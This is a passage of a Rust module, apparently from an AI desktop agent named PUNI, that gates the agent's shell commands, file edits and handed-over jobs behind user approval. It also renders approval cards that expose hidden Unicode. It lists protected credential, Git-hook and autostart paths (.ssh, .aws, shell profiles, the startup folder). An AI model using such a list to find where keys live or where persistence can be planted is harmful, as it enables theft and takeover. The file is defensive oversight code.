//! Approval mode (`tools.coding.approval`): asks the user before the agent
//! runs shell commands, changes files or hands work to a coding CLI. Modes,
//! as in aizen and Claude Code:
//!
//! - `auto` (default): no questions, except for what cannot be undone
//!   (`git reset --hard`, deleting source folders, PUNI's own settings …).
//! - `smart`: commands that only look (`git status`, `ls`, `cargo check` …)
//!   and file edits (they have checkpoints, see `/rewind`) run; other shell
//!   commands, `coding_agent` and MCP calls that change something ask.
//! - `ask`: every shell command, file change, `coding_agent` and MCP call asks.
//!
//! Work for a turn nobody is asked in (a scheduled job, a message to another
//! chat, a task in HEARTBEAT.md) would run there unasked, so in both of these
//! modes it is asked about when it is handed over, each time, with the whole
//! order on the card ([`handed_over`]).
//!
//! "Allow for this chat" covers what was asked, not the whole tool: for a
//! command its beginning (`cargo test`, `npm run build`), never for programs
//! that run anything they are given (python, node, powershell, uvx). Text typed
//! into a running shell is judged like a command, text for another program asked
//! about per program.
//!
//! Turns of a local chat ask: those the user started, and those begun by the
//! end of his background command or helper, or by what comes back from a chat
//! he had this one write to: they go on with his work.
//! Channel chats and scheduled work (cron, triggers, the heartbeat) have nobody
//! to ask: they run as in `auto`, and what cannot be undone is refused there
//! (but not a copy that mirrors a folder, [`Risk::Mirrors`]: a nightly backup).
//! The question is an `approval_request` event; the GUI answers with
//! [`answer`]. Without an answer in 10 minutes ([`NOBODY_ANSWERED`]), or when
//! the turn is stopped, the call is denied. Whoever did not answer is away:
//! what has to be asked is refused at once then, until he writes again
//! (`turn_tools::Host::is_away`).

use serde_json::{json, Value};
use std::collections::HashMap;
use std::path::{Path, PathBuf};
use std::sync::Mutex;
use std::time::Duration;
use tokio::sync::oneshot;

use super::command_files::{self, Effect, Role};
use super::command_risk::{self, Dialect, Reader, Risk};
use crate::config::ExecToolConfig;
use crate::state::WorkspaceScope;

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Answer {
    Once,
    /// Allow this (see [`Waiting::remember`]) for the rest of the chat.
    Session,
    Deny,
}

struct Pending {
    chat_id: String,
    view: Waiting,
    tx: oneshot::Sender<Answer>,
}

/// A question as the GUI shows it.
#[derive(Debug, Clone, Default, PartialEq)]
pub struct Waiting {
    pub id: String,
    pub tool: String,
    /// What the call will do, in one line (or the whole command).
    pub summary: String,
    /// Why it is asked although the mode asks little: what would be lost
    /// ("deletes a folder"), or a whole sentence when a rule of the owner wants
    /// it. That one begins with a capital letter.
    pub why: String,
    /// What "allow for this chat" would cover ("cargo test"); empty when this
    /// has to be asked every time.
    pub remember: String,
    /// File tools: what they change, as the lines of a diff.
    pub detail: String,
    /// The folder a command runs in, when the call names one. `summary` ends
    /// with it too, in brackets, for front ends that do not know this field;
    /// it cannot be read out of there, for a command may end like that itself.
    pub folder: String,
}

static PENDING: Mutex<Option<HashMap<String, Pending>>> = Mutex::new(None);

/// Answers a pending question (from the GUI). Returns false when it is gone.
pub fn answer(id: &str, a: Answer) -> bool {
    let p = PENDING.lock().unwrap().as_mut().and_then(|m| m.remove(id));
    p.is_some_and(|p| p.tx.send(a).is_ok())
}

/// Questions waiting in a chat, oldest first.
pub fn pending(chat_id: &str) -> Vec<Waiting> {
    let guard = PENDING.lock().unwrap();
    let mut v: Vec<Waiting> = guard.as_ref().map(|m| m.values().filter(|p| p.chat_id == chat_id).map(|p| p.view.clone()).collect()).unwrap_or_default();
    v.sort_by(|a, b| a.id.cmp(&b.id));
    v
}

/// Questions waiting across all chats as `(chat_id, view)`, oldest first.
pub fn all_pending() -> Vec<(String, Waiting)> {
    let guard = PENDING.lock().unwrap_or_else(|p| p.into_inner());
    let mut v: Vec<(String, Waiting)> = guard
        .as_ref()
        .map(|m| m.values().map(|p| (p.chat_id.clone(), p.view.clone())).collect())
        .unwrap_or_default();
    v.sort_by(|a, b| a.1.id.cmp(&b.1.id));
    v
}

/// The chat id owning a pending approval request, if it is still waiting.
pub fn chat_of(id: &str) -> Option<String> {
    PENDING.lock().unwrap_or_else(|p| p.into_inner()).as_ref()?.get(id).map(|p| p.chat_id.clone())
}

/// Tools that change things.
fn gated(tool: &str) -> bool {
    matches!(tool, "exec" | "write_file" | "edit_file" | "apply_patch" | "coding_agent" | "call_tool" | "run_cli_app") || tool.starts_with("mcp_")
}

fn is_file_tool(tool: &str) -> bool {
    matches!(tool, "write_file" | "edit_file" | "apply_patch")
}

/// A shell command that only looks (see [`command_risk`]), in the shell it asks for.
pub fn is_read_only_command(cmd: &str, shell: Option<&str>) -> bool {
    let dialect = crate::tools::shell_pick::pick(cmd, shell).map(|p| p.dialect()).unwrap_or(command_risk::Dialect::PowerShell);
    command_risk::classify(cmd, dialect, None) == Risk::ReadOnly
}

/// A path as it is compared here: `\\localhost\C$\…` and a short name are the
/// same file.
fn plain(path: &Path) -> String {
    crate::workspaces::clean_win_path(&crate::rules::real_path(path)).replace('/', "\\").to_lowercase()
}

/// What a [`plain`] path is called in PUNI's own workspace, as far as something
/// there makes PUNI work by itself. `None` for all others.
fn in_own_folder(clean: &str) -> Option<String> {
    // (Nearly every path ends here, before a folder is looked up.)
    if !["\\cron", "\\triggers", "\\heartbeat.md"].iter().any(|n| clean.contains(n)) {
        return None;
    }
    crate::cron_jobs::workspaces().iter().find_map(|w| clean.strip_prefix(&plain(w))?.strip_prefix('\\').map(str::to_string))
}

/// PUNI's list of tasks it looks after by itself, every half hour.
fn is_heartbeat(path: &Path) -> bool {
    in_own_folder(&plain(path)).as_deref() == Some("heartbeat.md")
}

/// Why a change of that list is asked about in `smart` and `ask`.
const LATER: &str = "gives PUNI work that it does later without asking";

/// Files whose change reaches beyond the task: they decide what runs later,
/// who may sign in, or how PUNI itself behaves.
pub fn protected_path(path: &Path) -> Option<&'static str> {
    let clean = plain(path);
    let data = crate::workspaces::clean_win_path(&crate::config::data_dir()).replace('/', "\\").to_lowercase();
    if let Some(rest) = clean.strip_prefix(&data).and_then(|r| r.strip_prefix('\\')) {
        // (The copies PUNI keeps of config.json may become the settings again.
        // The devices of PUNI Remote may command it, and a program in `crew` or
        // `facade` is started by it: `crew::candidate_dirs`.
        // Whoever stands in pairing.json or in Linear's list may command it over
        // a chat channel, and so may the server WeChat's account names. The
        // programs of `run_cli_app` stand in `cli_apps_installed.json`, what was
        // allowed for a chat in the database under `sessions`.)
        let settings = rest == "desktop.json" || rest.starts_with("config.") && rest.ends_with(".json") || rest.starts_with("pairing.") || rest.starts_with("cli_apps_");
        if settings || ["auth", "plugin-data", "remote", "crew", "facade", "linear", "weixin", "sessions"].iter().any(|d| rest.strip_prefix(d).is_some_and(|r| r.is_empty() || r.starts_with('\\'))) {
            return Some("changes PUNI's own settings or sign-ins");
        }
        // The owner's rules and which project rules they approved: changed in Settings only.
        if rest == "rules.md" || rest == "rules-trust.json" || rest == "rules-held.md" {
            return Some("changes the owner's rules");
        }
    }
    // A job or a message for a trigger written straight into its file. (Other
    // files in these folders are nobody's business.)
    if in_own_folder(&clean).is_some_and(|f| matches!(f.as_str(), "cron" | "triggers" | "triggers\\queue") || ["cron\\jobs.", "triggers\\triggers.", "triggers\\queue\\"].iter().any(|n| f.starts_with(n))) {
        return Some("changes PUNI's own scheduled tasks or triggers");
    }
    let name = clean.rsplit('\\').next().unwrap_or("");
    if clean.contains("\\.git\\") {
        return Some("changes Git's own files (hooks there run by themselves)");
    }
    if clean.contains("\\.ssh\\") || clean.contains("\\.aws\\") || clean.contains("\\.gnupg\\") || clean.contains("\\.kube\\") {
        return Some("changes keys or sign-in files");
    }
    if clean.contains("\\start menu\\programs\\startup\\") || name == "profile.ps1" || name.ends_with("_profile.ps1") || matches!(name, ".bashrc" | ".bash_profile" | ".profile" | ".zshrc" | ".gitconfig") {
        return Some("changes what runs by itself at sign-in or in every shell");
    }
    let windir = std::env::var("SystemRoot").unwrap_or_else(|_| r"C:\Windows".into()).to_lowercase();
    if clean.starts_with(&format!("{windir}\\")) {
        return Some("changes a file of Windows");
    }
    None
}

/// What a call is judged by.
pub struct Gate<'a> {
    pub mode: &'a str,
    pub scope: &'a WorkspaceScope,
    pub exec: &'a ExecToolConfig,
    /// The user is there and can answer.
    pub can_ask: bool,
    /// What was allowed for this chat (session metadata `approved_tools`).
    pub allowed: &'a [String],
    /// The MCP server says this tool only reads.
    pub mcp_reads: bool,
}

#[derive(Debug, Clone, PartialEq)]
pub enum Decision {
    Run,
    Ask {
        why: String,
        /// What to remember when the user allows it for the chat.
        remember: Vec<String>,
    },
    /// The tool result to give instead.
    Refuse(String),
}

const EXEC: &str = "exec: ";
/// Every command that only looks, whatever it is.
pub const LOOKING: &str = "commands that only look";
pub const FILES: &str = "file changes";
/// Text typed into one running command: "typing into psql db (exec-1a2b3c4d)".
pub const TYPING: &str = "typing into ";

/// Why a command that does this to files is asked about whatever else it does
/// ([`protected_path`]), and whether it writes into PUNI's list of tasks.
fn reaches(touched: &[Effect]) -> (Option<&'static str>, bool) {
    use crate::workspaces::path_is_within as within;
    // A wildcard also stands for what it matches: `<data>/*.json`.
    let until = std::time::Instant::now() + command_files::LOOK;
    let own = command_files::resolved(&crate::config::data_dir());
    let mut each = touched.iter().flat_map(|e| {
        let itself = e.path.to_string_lossy().contains(['*', '?']).then(|| command_files::resolved(&e.path));
        itself.into_iter().chain(command_files::real_until(&e.path, true, false, until).0).map(move |p| (e, p))
    });
    let mut later = false;
    let why = each.find_map(|(e, p)| {
        later |= p.file_name().is_some_and(|n| n.eq_ignore_ascii_case("heartbeat.md")) && is_heartbeat(&p);
        // An archive may hold any file, so in `.ssh`, `.git` and PUNI's own folder
        // also one that counts. The same goes for the copy of a whole folder that
        // is laid over PUNI's own. (Not for its workspace, where a chat without a
        // project works and unpacks what it is given.)
        let any = match e.role {
            Role::Unpacks => true,
            Role::Writes | Role::Moves => !e.folder && within(&own, &p) && within(&p, &own),
            _ => false,
        };
        protected_path(&p).or_else(|| any.then(|| protected_path(&p.join("config.json"))).flatten())
    });
    (why, later)
}

/// The beginnings of commands among what was allowed.
fn commands_in(allowed: &[String]) -> Vec<String> {
    allowed.iter().filter_map(|a| a.strip_prefix(EXEC).map(str::to_string)).collect()
}

/// Whether a call may run, has to be asked, or is refused.
pub fn decide(g: &Gate, tool: &str, args: &Value) -> Decision {
    // The user wants to be asked about more than what cannot be undone.
    let asks = matches!(g.mode, "smart" | "ask");
    if tool == "cron" {
        // The check of a scheduled job is a command, tried at once and run ever after.
        let check = args.get("check").and_then(Value::as_str).filter(|c| !c.trim().is_empty());
        let judged = check.map_or(Decision::Run, |c| decide(g, "exec", &json!({ "command": c })));
        if matches!(judged, Decision::Refuse(_)) || !(asks && g.can_ask && crate::cron_jobs::hands_over(args)) {
            return judged;
        }
        // Its message is an order, too: when it runs, nobody is asked about anything.
        let why = if let Decision::Ask { why, .. } = judged { why } else { String::new() };
        return Decision::Ask { why, remember: Vec::new() };
    }
    let ask = |why: String, remember: Vec<String>| {
        if g.can_ask {
            Decision::Ask { why, remember }
        } else {
            Decision::Run
        }
    };
    let final_ask = |why: &str| {
        if g.can_ask {
            Decision::Ask { why: why.to_string(), remember: Vec::new() }
        } else {
            Decision::Refuse(format!("Error: refused: it {why}, and nobody can be asked here. Find a way that can be undone, or tell the user what to do."))
        }
    };
    if tool == "send_session_message" {
        return if asks { ask(String::new(), Vec::new()) } else { Decision::Run };
    }
    if tool == "exec" {
        let shell = args.get("shell").and_then(Value::as_str);
        let (command, dir) = (crate::tools::shell::command_of(args).unwrap_or(""), crate::tools::shell::folder_of(args));
        let mut later = false;
        if let Some(why) = crate::tools::shell::outside(command, shell, g.scope, dir) {
            return Decision::Refuse(why);
        }
        // A command that would change PUNI's settings, sign-ins or the owner's
        // rules, as the file tools would: asked, or refused where nobody can be.
        if !is_read_only_command(command, shell) {
            let dialect = crate::tools::shell_pick::pick(command, shell).map(|p| p.dialect()).unwrap_or(Dialect::PowerShell);
            let cwd = dir.and_then(|d| crate::workspaces::resolve_scoped_path(d.trim(), g.scope).ok()).unwrap_or_else(|| PathBuf::from(&g.scope.project_path));
            let (why, tasks) = reaches(&command_risk::changes(command, dialect, Some(&cwd)));
            if let Some(why) = why {
                return final_ask(why);
            }
            later = tasks;
        }
        let (risk, dialect) = crate::tools::shell::risk_of(command, shell, g.scope, dir);
        return match risk {
            // The tool itself refuses these, with the reason.
            Risk::Forbidden(_) => Decision::Run,
            Risk::Dangerous(_) | Risk::Mirrors(_) if crate::tools::shell::explicitly_allowed(g.exec, command, dialect) => Decision::Run,
            Risk::Dangerous(why) => final_ask(&why),
            Risk::Mirrors(why) => ask(why, Vec::new()),
            Risk::ReadOnly if g.mode != "ask" => Decision::Run,
            _ if !matches!(g.mode, "smart" | "ask") => Decision::Run,
            _ => {
                if later {
                    return ask(LATER.to_string(), Vec::new());
                }
                if risk == Risk::ReadOnly {
                    return if g.allowed.iter().any(|a| a == LOOKING) { Decision::Run } else { ask(String::new(), vec![LOOKING.to_string()]) };
                }
                if command_risk::remembered(command, dialect, &commands_in(g.allowed)) {
                    return Decision::Run;
                }
                ask(String::new(), command_risk::remember_as(command, dialect).unwrap_or_default().into_iter().map(|p| format!("{EXEC}{p}")).collect())
            }
        };
    }
    if tool == "exec_session" {
        let s = |k: &str| args.get(k).and_then(Value::as_str);
        if let Some(begun) = as_exec(tool, args) {
            return decide(g, "exec", &begun);
        }
        // Only these type nothing: under any other name (`paste`, `submit`) the tool
        // types what stands in `input`.
        if matches!(s("action"), Some("list" | "kill" | "poll")) {
            return Decision::Run;
        }
        let Some(input) = s("input").filter(|t| !t.trim().is_empty()) else { return Decision::Run };
        let id = s("session_id").unwrap_or("").trim();
        // Not running any more: the tool says so.
        let Some(t) = crate::tools::shell::typed(id, input, g.scope) else { return Decision::Run };
        if let Some(why) = crate::tools::shell::typed_outside(&t, g.scope) {
            return Decision::Refuse(why);
        }
        // What a shell on this PC is told to change counts as if it stood in a
        // command: seen from where that shell is, as far as that is known.
        let mut later = false;
        if let Reader::Shell { dialect, here: true } = t.reader {
            if t.risk != Risk::ReadOnly {
                let (why, tasks) = reaches(&command_risk::changes(&t.text, dialect, t.to.cwd.as_deref()));
                if let Some(why) = why {
                    return final_ask(why);
                }
                later = tasks;
            }
        }
        let program: String = t.to.command.lines().next().unwrap_or("").chars().take(60).collect();
        let this = format!("{TYPING}{program} ({id})");
        return match t.risk {
            // The tool itself refuses these, with the reason.
            Risk::Forbidden(_) => Decision::Run,
            Risk::Dangerous(_) | Risk::Mirrors(_) if t.allowed(g.exec) => Decision::Run,
            Risk::Dangerous(why) => final_ask(&why),
            Risk::Mirrors(why) => ask(why, Vec::new()),
            _ if later && asks => ask(LATER.to_string(), Vec::new()),
            _ if !matches!(g.mode, "smart" | "ask") || g.allowed.contains(&this) => Decision::Run,
            Risk::ReadOnly if g.mode == "smart" => Decision::Run,
            Risk::Normal if matches!(t.reader, Reader::Shell { dialect, .. } if command_risk::remembered(&t.text, dialect, &commands_in(g.allowed))) => Decision::Run,
            _ => ask(String::new(), vec![this]),
        };
    }
    if tool == "crew" {
        let action = args.get("action").and_then(Value::as_str).unwrap_or("").trim().to_ascii_lowercase();
        if action.is_empty() || crate::crew::is_read_only_tool_call(args) {
            return Decision::Run;
        }
        match action.as_str() {
            // The options of ssh can also start a program on this PC (ProxyCommand).
            "mesh_add" | "mesh_connect" => return final_ask("connects to another computer over SSH"),
            // Mostly words for an AI. But it is a terminal, and `!` in front of
            // a line, or a shell in it, runs what is typed.
            "type" => {
                let text = args.get("text").and_then(Value::as_str).unwrap_or("");
                let text: Vec<&str> = text.lines().map(|l| l.trim_start().strip_prefix('!').unwrap_or(l)).collect();
                let text = text.join("\n");
                let dialect = crate::tools::shell_pick::pick(&text, None).map(|p| p.dialect()).unwrap_or(Dialect::PowerShell);
                let place = command_risk::Place { cwd: None, workspace: Path::new(&g.scope.project_path) };
                let risk = command_risk::classify(&text, dialect, Some(&place));
                if let Risk::Forbidden(why) = &risk {
                    return Decision::Refuse(format!("Error: refused: it {why}."));
                }
                // (Only what is known to change a file: `xem ~/.gitconfig` are words.)
                let runs = command_risk::runs(&text, dialect, None);
                let changes = runs.iter().flat_map(|r| command_files::effects(r, None)).filter(|e| !matches!(e.role, Role::Reads | Role::Uses | Role::Maybe));
                if let Some(why) = reaches(&changes.collect::<Vec<_>>()).0 {
                    return final_ask(why);
                }
                match risk {
                    Risk::Dangerous(why) if !crate::tools::shell::explicitly_allowed(g.exec, &text, dialect) => return final_ask(&why),
                    Risk::Mirrors(why) if !crate::tools::shell::explicitly_allowed(g.exec, &text, dialect) => return ask(why, Vec::new()),
                    _ => {}
                }
            }
            _ => {}
        }
        let this = format!("crew {action}");
        return if !matches!(g.mode, "smart" | "ask") || g.allowed.contains(&this) { Decision::Run } else { ask(String::new(), vec![this]) };
    }
    if is_file_tool(tool) {
        let files = super::checkpoint::paths_for(tool, args, g.scope);
        if let Some(why) = files.iter().find_map(|f| protected_path(f)) {
            return final_ask(why);
        }
        if asks && files.iter().any(|f| is_heartbeat(f)) {
            return ask(LATER.to_string(), Vec::new());
        }
        if g.mode == "ask" && !g.allowed.iter().any(|a| a == FILES || a == tool) {
            return ask(String::new(), vec![FILES.to_string()]);
        }
        return Decision::Run;
    }
    if !gated(tool) || !matches!(g.mode, "smart" | "ask") || (g.mode == "smart" && g.mcp_reads) {
        return Decision::Run;
    }
    // An MCP tool is remembered by its own name, not as "call_tool".
    let what = if tool == "call_tool" { args.get("name").and_then(Value::as_str).unwrap_or(tool) } else { tool };
    if g.allowed.iter().any(|a| a == what) {
        return Decision::Run;
    }
    ask(String::new(), vec![what.to_string()])
}

/// Longest text in a question.
const SHOWN: usize = 12_000;

/// Nobody can allow what they do not see: a text that had to be cut says so,
/// and keeps its end, where things hide.
fn shown(text: String) -> String {
    let n = text.chars().count();
    if n <= SHOWN {
        return text;
    }
    let head: String = text.chars().take(SHOWN * 2 / 3).collect();
    let tail: String = text.chars().skip(n - SHOWN / 3).collect();
    format!("{head}\n… ({} characters not shown) …\n{tail}", n - SHOWN * 2 / 3 - SHOWN / 3)
}

/// Characters nobody sees, or that turn the order of the text around them.
fn unseen(c: char) -> bool {
    c.is_control()
        || matches!(c, '\u{ad}' | '\u{34f}' | '\u{61c}' | '\u{115f}' | '\u{1160}' | '\u{17b4}' | '\u{17b5}' | '\u{180b}'..='\u{180f}' | '\u{200b}'..='\u{200f}' | '\u{2028}'..='\u{202e}' | '\u{2060}'..='\u{206f}' | '\u{2800}' | '\u{3164}' | '\u{fe00}'..='\u{fe0f}' | '\u{feff}' | '\u{ffa0}' | '\u{fff9}'..='\u{fffb}' | '\u{e0000}'..='\u{e0fff}')
}

/// Text on a card as it really is: what nobody would see is written out
/// (`\u{202e}`), and a gap that would push the rest out of sight is said instead.
/// The parts of an emoji may stay, they belong to a sign that shows.
fn seen(text: &str) -> String {
    const GAP: usize = 80;
    let too_wide = |gap: usize| if gap > GAP { say!("… ({} blanks) … ", "… ({} khoảng trắng) … ", gap - GAP) } else { String::new() };
    let mut out = String::with_capacity(text.len());
    let (mut before, mut gap) = (' ', 0);
    let text = text.replace("\r\n", "\n");
    let mut chars = text.chars().peekable();
    while let Some(c) = chars.next() {
        if matches!(c, '\n' | '\t') || c.is_whitespace() && !unseen(c) {
            gap += 1;
            if gap <= GAP {
                out.push(c);
            }
        } else {
            out.push_str(&too_wide(gap));
            gap = 0;
            // (Some signs, such as ™ and ©, stand below the others, and a digit is
            // one only in its box, U+20E3.)
            let of_a_sign = match before {
                '\u{fe0f}' => c == '\u{200d}',
                '0'..='9' | '#' | '*' => c == '\u{fe0f}' && chars.peek() == Some(&'\u{20e3}'),
                '\u{a9}' | '\u{ae}' | '\u{203c}' | '\u{2049}' | '\u{2122}' | '\u{2139}' => c == '\u{fe0f}',
                _ => matches!(c, '\u{fe0f}' | '\u{200d}') && before >= '\u{2190}' && !unseen(before),
            };
            if unseen(c) && !of_a_sign {
                out.extend(c.escape_unicode());
            } else {
                out.push(c);
            }
        }
        before = c;
    }
    out + &too_wide(gap)
}

/// One thing on a card, `name: value`. Further lines of the value stand behind a
/// bar, so that none of them passes for another thing, and one that is too long
/// says how much is missing.
fn field(name: &str, value: &str, most: usize) -> String {
    let mut value = seen(value.trim_end_matches(['\r', '\n']));
    let n = value.chars().count();
    if n > most {
        let (head, tail) = (most * 2 / 3, most / 3);
        let left_out = n - head - tail;
        let note = say!("… ({left_out} characters not shown) …", "… (không hiện {left_out} ký tự) …");
        value = format!("{}\n{note}\n{}", value.chars().take(head).collect::<String>(), value.chars().skip(n - tail).collect::<String>());
    }
    format!("{name}: {}", value.replace('\n', "\n  | "))
}

/// Room for the long values of a card, in characters: with what stands around
/// them it stays below [`SHOWN`], where the whole would be cut in the middle.
const VALUES: usize = 9_000;

/// All arguments of a call, one below the other: what is done to whom first, the
/// long texts last. Leaving one out would be asking about something else.
fn arguments(args: &Value) -> String {
    const FIRST: &[&str] = &["action", "to", "command", "url", "path", "file_path", "source", "destination", "name", "args", "title", "subject", "query"];
    const LONG: usize = 300;
    let Some(all) = args.as_object() else { return if args.is_null() { String::new() } else { seen(&args.to_string()) } };
    let mut all: Vec<(&str, String)> = all.iter().map(|(k, v)| (k.as_str(), v.as_str().map_or_else(|| v.to_string(), str::to_string))).collect();
    all.sort_by_key(|(k, v)| (FIRST.iter().position(|f| f == k).unwrap_or(FIRST.len()), v.chars().count() > LONG));
    let long = all.iter().filter(|(_, v)| v.chars().count() > LONG).count();
    let most = (VALUES / long.max(1)).max(LONG);
    /// (An odd one in quotes, or it could look like a name with its value.)
    fn name(k: &str) -> String {
        if !k.is_empty() && k.chars().all(|c| c.is_alphanumeric() || "_-.$".contains(c)) { k.to_string() } else { seen(&json!(k).to_string()) }
    }
    all.iter().map(|(k, v)| field(&name(k), v, most)).collect::<Vec<_>>().join("\n")
}

/// The `exec` call that the older form of `exec_session` stands for, which begins
/// a command: it hands on these two (`tools::execute_tool`).
fn as_exec(tool: &str, args: &Value) -> Option<Value> {
    let begins = tool == "exec_session" && args.get("action").and_then(Value::as_str) == Some("start");
    begins.then(|| json!({ "command": args.get("command"), "working_dir": args.get("working_dir") }))
}

/// The folder a call names for the command it runs.
fn folder(tool: &str, args: &Value) -> String {
    let begun = as_exec(tool, args);
    let dir = if begun.is_some() || tool == "exec" { crate::tools::shell::folder_of(begun.as_ref().unwrap_or(args)) } else { None };
    dir.unwrap_or("").to_string()
}

/// A chat as the user knows it: by its title.
pub(crate) fn chat_name(state: &crate::state::AppState, key: &str) -> String {
    let title = state.db.lock().unwrap().title_of(key).unwrap_or_default();
    if title.trim().is_empty() { key.to_string() } else { format!("“{}”", title.trim()) }
}

/// The question for work that a turn does in which nobody is asked: the whole
/// order, when it runs and in which chat. `None` for all other calls.
async fn handed_over(state: &crate::state::AppState, session_key: &str, tool: &str, args: &Value) -> Option<String> {
    let (title, lines) = match tool {
        "cron" => {
            let cfg = state.config.read().await.clone();
            crate::cron_jobs::order(state, &cfg, session_key, args)?
        }
        "send_session_message" => {
            let s = |k: &str| args.get(k).and_then(Value::as_str).unwrap_or("").trim();
            let chat = crate::tools::resolve_handle(state, s("to")).map_or_else(|_| s("to").to_string(), |key| format!("{} ({})", chat_name(state, &key), s("to")));
            let title = say!("A message to another chat. There PUNI does what it says by itself, without asking you.", "Nhắn sang một chat khác. Ở chat đó PUNI tự làm theo, không hỏi lại bạn.");
            (title, vec![(say!("to", "tới"), chat), (say!("message", "nội dung"), s("content").to_string())])
        }
        _ => return None,
    };
    let lines: Vec<String> = lines.iter().map(|(name, value)| field(name, value, VALUES)).collect();
    Some(shown(format!("{title}\n{}", lines.join("\n"))))
}

/// The longest change on a card, in lines and in bytes (it is sent to phones, too).
const CHANGE: (usize, usize) = (5_000, 300_000);
/// The longest line of it: what is behind that goes on in the next one, for a phone
/// can draw no line of any width.
const LINE: usize = 2_000;

/// A change as it stands on the card: all of it, or nobody could read what they
/// allow. Of one that is even longer the beginning and the end, where things hide,
/// and between them how many lines are missing (the phone finds the number there,
/// `DiffParser.notSent`).
fn change(lines: Vec<String>) -> String {
    let mut rows: Vec<String> = Vec::with_capacity(lines.len());
    for line in lines {
        if line.len() <= LINE {
            rows.push(line);
            continue;
        }
        let sign = if line.starts_with(['+', '-', ' ']) { &line[..1] } else { "" };
        let all: Vec<char> = line.chars().collect();
        for (n, part) in all.chunks(LINE).enumerate() {
            let part: String = part.iter().collect();
            rows.push(if n == 0 { part } else { format!("{sign}…{part}") });
        }
    }
    let (most, room) = CHANGE;
    if rows.len() <= most && rows.iter().map(|r| r.len() + 1).sum::<usize>() <= room {
        return rows.join("\n");
    }
    /// How many of them have room.
    fn fit<'a>(rows: impl Iterator<Item = &'a String>, most: usize, mut room: usize) -> usize {
        rows.take(most)
            .take_while(|r| {
                let fits = r.len() < room;
                room = room.saturating_sub(r.len() + 1);
                fits
            })
            .count()
    }
    let head = fit(rows.iter(), most * 2 / 3, room * 2 / 3);
    let tail = fit(rows[head..].iter().rev(), most / 3, room / 3);
    let left_out = rows.len() - head - tail;
    let note = say!("… ({left_out} lines not shown) …", "… (không hiện {left_out} dòng) …");
    format!("{}\n{note}\n{}", rows[..head].join("\n"), rows[rows.len() - tail..].join("\n"))
}

/// What a file tool would change, as the lines of a diff, for the question.
/// Empty for other tools.
pub fn detail(tool: &str, args: &Value) -> String {
    // All names `apply_patch` takes (`patch::read_edit`): in the lists of single
    // files nobody has mended them before.
    const PATH: &[&str] = &["path", "file_path", "file", "filename"];
    const OLD: &[&str] = &["old_text", "old_string", "old_str", "search", "old"];
    const NEW: &[&str] = &["new_text", "new_string", "new_str", "replace", "new", "content"];
    fn text<'a>(v: &'a Value, keys: &[&str]) -> &'a str {
        keys.iter().find_map(|k| v.get(*k).and_then(Value::as_str)).unwrap_or("")
    }
    /// The edits of a patch, each with its file: an entry may hold a list of its
    /// own, for the file it names.
    fn edits<'a>(list: &'a Value, outer: &'a str) -> Vec<(&'a Value, &'a str)> {
        let own = |e: &'a Value| {
            let path = Some(text(e, PATH)).filter(|p| !p.trim().is_empty()).unwrap_or(outer);
            match e.get("edits") {
                Some(own) if own.is_array() => edits(own, path),
                _ => vec![(e, path)],
            }
        };
        list.as_array().into_iter().flatten().flat_map(own).collect()
    }
    // Positions in the snippet say nothing about the file: only the changes.
    let diff = |old: &str, new: &str| -> Vec<String> {
        let d = crate::tools::unified_diff(old, new, 2, usize::MAX);
        d.lines().enumerate().filter_map(|(i, l)| if l.starts_with("@@ -") { (i > 0).then(|| "@@".to_string()) } else { Some(l.to_string()) }).collect()
    };
    // One pair of lines looks like one change, but it may stand for a hundred.
    let everywhere = |e: &Value| ["replace_all", "replaceAll", "allow_multiple"].iter().any(|k| e.get(*k).and_then(Value::as_bool) == Some(true)) && !text(e, OLD).is_empty();
    let lines = match tool {
        // The second call of a write that was turned down holds no text.
        "write_file" if args.get("content").is_none() && args.get("confirm").and_then(Value::as_bool) == Some(true) => vec![say!("(the text of the call before, which has not been written yet)", "(nội dung của lần gọi trước, chưa được ghi vào tệp)")],
        "write_file" => diff("", text(args, &["content"])),
        "edit_file" => {
            let head = everywhere(args).then(|| format!("@@ {}", say!("every place in the file with this text is changed", "sửa mọi chỗ có đoạn này trong tệp")));
            head.into_iter().chain(diff(text(args, &["old_text"]), text(args, &["new_text"]))).collect()
        }
        // (Both may be given, and both are done.)
        "apply_patch" => {
            let edits = edits(args.get("edits").unwrap_or(&Value::Null), text(args, PATH)).into_iter().flat_map(|(e, path)| {
                let (old, to) = (text(e, OLD), text(e, &["new_path", "to", "move_to", "target"]));
                let action = Some(text(e, &["action", "type", "op"])).filter(|a| !a.trim().is_empty()).unwrap_or(if !to.is_empty() { "move" } else if old.is_empty() { "create" } else { "replace" });
                let all = if everywhere(e) { say!(" (every place in the file with this text)", " (mọi chỗ có đoạn này trong tệp)") } else { String::new() };
                let head = format!("@@ {action} {path}{}{all}", if to.is_empty() { String::new() } else { format!(" → {to}") });
                std::iter::once(head).chain(diff(old, text(e, NEW)))
            });
            text(args, &["patch", "input", "diff", "patch_text"]).lines().map(str::to_string).chain(edits).collect()
        }
        _ => Vec::new(),
    };
    change(lines)
}

/// What the call will do, for the question: the whole command, one line, or for a
/// tool without a form of its own every argument.
pub fn summary(tool: &str, args: &Value) -> String {
    let s = |k: &str| args.get(k).and_then(Value::as_str).unwrap_or("").to_string();
    let text = match tool {
        "exec" | "exec_session" if tool == "exec" || s("action") == "start" => {
            let dir = folder(tool, args);
            format!("{}{}", crate::tools::shell::command_of(args).unwrap_or(""), if dir.is_empty() { String::new() } else { format!("\n({dir})") })
        }
        "exec_session" => {
            let input = s("input");
            let lines: Vec<String> = input.lines().map(|l| format!("> {l}")).collect();
            let to = crate::exec_sessions::typing(s("session_id").trim()).map(|t| format!("{}\n", t.command)).unwrap_or_default();
            format!("{to}{}", lines.join("\n"))
        }
        "write_file" => format!("Write {}", s("path")),
        "edit_file" => format!("Edit {}", s("path")),
        "apply_patch" => {
            let dir = s("working_dir");
            // As the tool itself reads it.
            let paths = crate::tools::patch::paths(args);
            format!("Patch {}", paths.iter().map(|p| if dir.is_empty() { p.clone() } else { Path::new(&dir).join(p).to_string_lossy().into_owned() }).collect::<Vec<_>>().join(", "))
        }
        "coding_agent" => format!("Hand to {}: {}", s("agent"), s("task")),
        "crew" => {
            let all = args.get("all").and_then(Value::as_bool) == Some(true);
            let ssh = args.get("ssh_args").and_then(Value::as_array).into_iter().flatten().filter_map(Value::as_str).map(str::to_string);
            let names = ["cli", "blueprint", "name", "target", "machine", "worktree"].into_iter().map(|k| s(k)).chain(all.then(|| "all".to_string())).chain(ssh);
            let head: Vec<String> = std::iter::once(format!("PUNI Crew: {}", s("action"))).chain(names).filter(|w| !w.is_empty()).collect();
